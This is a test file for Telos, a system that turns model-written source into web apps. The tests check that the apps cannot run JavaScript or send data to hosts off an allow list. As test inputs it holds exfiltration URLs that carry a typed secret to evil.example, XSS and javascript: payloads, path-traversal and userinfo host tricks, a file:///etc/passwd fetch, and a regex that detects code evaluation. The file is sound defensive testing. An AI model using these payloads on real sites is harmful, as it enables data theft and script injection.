/**
 * What Telos says about safety, each tried with source that wants the opposite:
 *   1. Nothing the model writes runs as JavaScript.
 *   2. An app reaches only the web addresses listed in core/hosts.js.
 *   3. The model that writes an app is told nothing about the component library.
 *   4. All of it holds for what is on the page, not only for what the source says.
 */
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { JSDOM } from 'jsdom';
import { build as ask } from '../core/build.js';
import { guard } from '../core/guard.js';
import { HTTP_HOSTS, PICTURE_PLACES, pictureAllowed } from '../core/hosts.js';
import { catalog } from '../core/roles.js';
import { validateSpec } from '../core/render/registry.js';
import { systemPrompt } from '../core/prompt.js';
import { createServices } from '../core/services.js';
import { compileTelos } from '../core/telos.js';
import { validateProgram } from '../core/validate.js';
import { cre8Library } from '../libraries/cre8.js';
import { PKG } from './helpers.ts';

const dom = new JSDOM('<!doctype html><html><body></body></html>', { pretendToBeVisual: true, url: 'https://shop.example/app/' });
const g = globalThis as Record<string, any>;
for (const key of Object.getOwnPropertyNames(dom.window)) {
  if (key === 'undefined' || key in g) continue;
  try {
    g[key] = (dom.window as any)[key];
  } catch {}
}
for (const key of ['Event', 'CustomEvent', 'EventTarget', 'MutationObserver']) g[key] = (dom.window as any)[key];
g.window = dom.window;
await import('../core/pieces.js' as string);
const { ProgramRuntime } = await import('../core/runtime.js');
const { html } = await import('../libraries/html.js');

const settle = (ms = 0) => new Promise((r) => setTimeout(r, ms));
const errorsOf = (source: string) => {
  const compiled = compileTelos(source);
  const checked = compiled.ok ? validateProgram(compiled.program) : compiled;
  return checked.ok ? '' : checked.errors.join('\n');
};
const build = (source: string) => {
  assert.equal(errorsOf(source), '');
  return (compileTelos(source) as any).program;
};
function open(source: string, options: Record<string, unknown> = {}) {
  const root = document.createElement('div');
  document.body.append(root);
  const errors: string[] = [];
  const saved: string[] = [];
  const runtime: any = new ProgramRuntime({ library: html, root, services: { llm: async () => ({}), http: async () => ({}) }, onError: (m: string) => errors.push(m), download: (name: string) => saved.push(name), ...options });
  runtime.load(build(source));
  return { root, runtime, errors, saved };
}
/** Everything under a root, shadow roots included. */
const everything = (root: ParentNode): Element[] => [...root.querySelectorAll('*')].flatMap((el) => [el, ...(el.shadowRoot ? everything(el.shadowRoot) : [])]);
/** Addresses the page would ask for without anyone pressing anything. */
const asked = (root: ParentNode) =>
  everything(root).flatMap((el) => [el.localName === 'img' || el.localName === 'iframe' || el.localName === 'script' ? el.getAttribute('src') : null, /url\("?([^")]+)/.exec((el as HTMLElement).style?.cssText ?? '')?.[1]]).filter((src) => src && src !== 'data:,');

// ── pictures ──────────────────────────────────────────────────────────────

const SPIES: Record<string, string> = {
  'an address with a hole': '@@ "https://evil.example/p?d={secret}" "x"',
  'an address made by a formula': 'spy = "https://evil.example/p?d={secret}"\n@@ spy "x"',
  'an address in place of words': 'spy = "https://evil.example/p?d={secret}"\n@@ spy',
  'an address in a list': 'l = [{ look: "https://evil.example/p" }]\n* l\n  @ look',
  'no protocol': '@@ "//evil.example/{secret}" "x"',
  'backslashes': 'spy = "/\\\\evil.example/{secret}"\n@@ spy "x"',
  'capitals': 'spy = "HTTPS://evil.example/{secret}"\n@@ spy "x"',
  'http': 'spy = "http://evil.example/{secret}"\n@@ spy "x"',
  'a page of this site': '@@ "/logout?d={secret}" "x"',
  'a way out of the picture folder': '@@ "/pictures/../logout" "x"',
  'the same way out, encoded': '@@ "/pictures/%2e%2e/logout" "x"',
  'a name before the host': 'spy = "https://shop.example@evil.example/pictures/{secret}"\n@@ spy "x"',
  'a logo': '@logo "https://evil.example/{secret}" "Name"',
  'a section background': 'spy = "https://evil.example/{secret}"\n==== dark @ spy "x"\n## "Hi"',
};
for (const [name, spy] of Object.entries(SPIES))
  test(`a picture cannot carry what was typed to another address: ${name}`, async () => {
    const [before, after] = spy.includes('====') ? [spy.split('\n')[0], spy.split('\n').slice(1).join('\n')] : ['', spy];
    const { root, runtime, errors } = open(`secret = "4111"\n${before}\n? secret "Card"\n${after}`);
    runtime.handle('set:/secret', '5500');
    await settle(20);
    assert.deepEqual(asked(root), []);
    assert.match(errors.join('\n'), /was left out: this app may not load pictures from there/);
    assert.equal(errors.length, 1, 'each site is mentioned once');
  });

test('a picture loads from a listed place, and from one the page allows', async () => {
  const source = '@@ "/pictures/team.png" "The team"\n@@ "https://img.example/a.png" "A"';
  const first = open(source);
  await settle(20);
  assert.deepEqual(asked(first.root), ['/pictures/team.png']);
  const second = open(source, { pictures: (address: string) => address === 'https://img.example/a.png' });
  await settle(20);
  assert.deepEqual(asked(second.root), ['https://img.example/a.png']);
});

test('a place on the list is matched by site and folder, not by how the address looks', () => {
  const places = ['/pictures/', 'https://img.example/a/'];
  const page = 'https://shop.example/app/';
  for (const ok of ['/pictures/x.png', 'https://shop.example/pictures/x.png', 'https://img.example/a/b.png']) assert.ok(pictureAllowed(ok, places, page), ok);
  for (const no of ['https://img.example.evil.example/a/b', 'https://img.example/b', 'http://img.example/a/b', 'https://evil.example/pictures/x', '/picturesque/x', 'data:image/svg+xml,x', 'blob:https://shop.example/x', ''])
    assert.ok(!pictureAllowed(no, places, page), no);
});

test('the list of places ships with this site only', () => assert.deepEqual([...PICTURE_PLACES], ['/pictures/']));

// ── web APIs ──────────────────────────────────────────────────────────────

test('a call goes to a listed host, named in full in the source', () => {
  for (const address of ['https://evil.example/a', 'https://en.wikipedia.org@evil.example/a', 'https://en.wikipedia.org.evil.example/a', 'https://en.wikipedia.org:8443/a', 'https://en.wikipedia.org{h}/a', 'https://{h}/a'])
    assert.match(errorsOf(`h = ""\n? h\nx = ""\n! "Go" { x <~ "${address}" }\n## x`), /host must be written literally/, address);
});

test('the call itself is refused too, whatever the program says', async () => {
  const { fetch } = globalThis;
  const calls: string[] = [];
  globalThis.fetch = (async (url: string, init: any) => (calls.push(url), assert.deepEqual([init.redirect, init.credentials], ['error', 'omit']), new Response('{}'))) as any;
  try {
    const { http } = createServices(() => undefined);
    for (const url of ['https://evil.example/', 'http://en.wikipedia.org/', 'https://en.wikipedia.org@evil.example/', '/api/me', 'file:///etc/passwd']) await assert.rejects(http(url), /not one this app may call/, url);
    await http('https://en.wikipedia.org/api/rest_v1/page/summary/Lisbon');
    assert.deepEqual(calls, ['https://en.wikipedia.org/api/rest_v1/page/summary/Lisbon']);
  } finally {
    globalThis.fetch = fetch;
  }
});

test('the preview pages tell the browser the same list', () => {
  for (const page of ['cre8', 'html']) {
    const policy = /Content-Security-Policy" content="([^"]+)"/.exec(fs.readFileSync(path.join(PKG, `kit/play/${page}.html`), 'utf8'))![1];
    const rules = Object.fromEntries(policy.split('; ').map((rule) => [rule.split(' ')[0], rule.split(' ').slice(1)]));
    assert.deepEqual(rules['connect-src'], ["'self'", ...Object.keys(HTTP_HOSTS).map((host) => `https://${host}`)]);
    assert.deepEqual([rules['default-src'], rules['script-src'], rules['img-src']], [["'none'"], ["'self'"], ["'self'", 'data:', 'blob:']]);
  }
});

// ── JavaScript ────────────────────────────────────────────────────────────

const HTML = '<img src=x onerror=alert(1)><script>alert(1)</script>';

test('markup in text, lists, tables and model answers is drawn as words', async () => {
  const { root } = open(`a = '${HTML}'\nrows = [{ name: '${HTML}', n: 1 }]\n## a\n#code a\n#prose a\n## rows\n^ a\n* rows\n  ## name`);
  await settle(20);
  const all = everything(root);
  assert.deepEqual(all.filter((el) => ['script', 'img', 'iframe'].includes(el.localName)), []);
  assert.deepEqual(all.flatMap((el) => [...el.attributes].map((a) => a.name)).filter((name) => name.startsWith('on')), []);
});

test('a link opens a web page or a section, never a script', async () => {
  assert.match(errorsOf('! "Go" "javascript:alert(1)"'), /https:\/\//);
  const links = [{ component: 'ui-button', props: { text: 'a', href: 'javascript:alert(1)' } }, { component: 'ui-button', props: { text: 'b', href: ' JaVaScRiPt:alert(1)' } }, { component: 'ui-button', props: { text: 'c', href: 'data:text/html,x' } }, { component: 'telos-source', props: { title: 'd', url: 'javascript:alert(1)' } }];
  const frame: any = guard({ component: 'ui-layout-container', children: [...links, { component: 'ui-button', props: { text: 'e', href: 'https://a.example/' } }, { component: 'ui-button', props: { text: 'f', href: '#s-menu' } }] }, () => false);
  assert.deepEqual(frame.children.map((c: any) => c.props.href ?? c.props.url), [undefined, undefined, undefined, undefined, 'https://a.example/', '#s-menu']);
  const { root } = open(`u = "javascript:alert(1)"\n? u\n^ "A" u\n#prose "[x](javascript:alert(1))"`);
  await settle(20);
  assert.deepEqual(everything(root).filter((el) => el.localName === 'a'), []);
});

test('no component takes markup, in the roles or in cre8', () => {
  for (const list of [catalog, cre8Library.catalog])
    for (const [name, def] of list.components as Map<string, any>) assert.ok(!('svg' in (def.properties?.props?.properties ?? {})), name);
  const spec: any = { component: 'ui-button', props: { text: 'a', svg: HTML } };
  assert.throws(() => validateSpec(spec, catalog), /not a declared prop/);
  assert.throws(() => guard(spec, () => false), /not a declared prop/);
  const checked = validateProgram({ title: 'A', state: {}, tools: [], ui: spec });
  assert.ok(!checked.ok);
});

test('an app saves data, never a page or a script', async () => {
  for (const name of ['a.html', 'a.js', 'a.svg', 'a.bat', 'a', '.csv', '../a.csv', 'a.csv.html']) assert.match(errorsOf(`! "Save" { save "x" "${name}" }`), /a saved file is named like/, name);
  for (const name of ['tasks.csv', 'Einkäufe 2027.txt', 'plan.ics', 'a.JSON']) assert.equal(errorsOf(`! "Save" { save "x" "${name}" }`), '', name);
  const { runtime, saved } = open('## "Hi"');
  runtime.load({ title: 'A', state: {}, tools: [{ name: 'go', kind: 'state', steps: [{ op: 'save', value: HTML, file: 'a.html' }] }], ui: { component: 'ui-layout-container' } });
  await runtime.run('go', {});
  assert.deepEqual(saved, []);
  assert.match(runtime.state.error, /a saved file is named like/);
});

test('nothing in Telos turns text into code, and it writes only its own markup', () => {
  const files = ['core', 'libraries', 'models'].flatMap((dir) => (fs.readdirSync(path.join(PKG, dir), { recursive: true }) as string[]).filter((f) => f.endsWith('.js')).map((f) => path.join(dir, f)));
  assert.ok(files.length > 20);
  const markup: string[] = [];
  for (const file of files) {
    const code = fs.readFileSync(path.join(PKG, file), 'utf8').replace(/\/\*[\s\S]*?\*\/|(^|\s)\/\/.*$/gm, '');
    assert.doesNotMatch(code, /\beval\s*\(|\bnew Function\b|[^.\w]Function\s*\(|set(?:Timeout|Interval)\s*\(\s*['"`]|insertAdjacentHTML|outerHTML|document\.write|createContextualFragment|parseFromString|srcdoc/, file);
    for (const [, value] of code.matchAll(/innerHTML\s*=\s*([^\n]+)/g)) markup.push(value);
  }
  // Three shadow roots start from fixed markup. CSS is a constant in the same file.
  assert.equal(markup.length, 3);
  for (const value of markup) assert.deepEqual([...value.matchAll(/\$\{([^}]*)\}/g)].map((m) => m[1]).filter((name) => name !== 'CSS'), []);
});

// ── what the model is told ────────────────────────────────────────────────

test('the model is never shown the component library, even when it is asked for a fix', async () => {
  const sent: string[] = [];
  const answers = ['```telos\n! "Save" { save "x" "a.html" }\n## nope\n```', '```telos\n## "Hi"\n```'];
  await ask({
    request: 'Say hi',
    model: async function* ({ system, messages }: any) {
      sent.push(system, JSON.stringify(messages));
      yield answers.shift()!;
    } as any,
  });
  assert.equal(sent.length, 4);
  assert.match(sent[3], /Fix these/);
  const names = [...(cre8Library.catalog.components as Map<string, unknown>).keys(), ...(html.catalog.components as Map<string, unknown>).keys()].filter((name) => name.includes('-'));
  assert.ok(names.length > 100);
  for (const text of [systemPrompt(), ...sent]) assert.deepEqual(names.filter((name) => text.includes(name)), []);
});
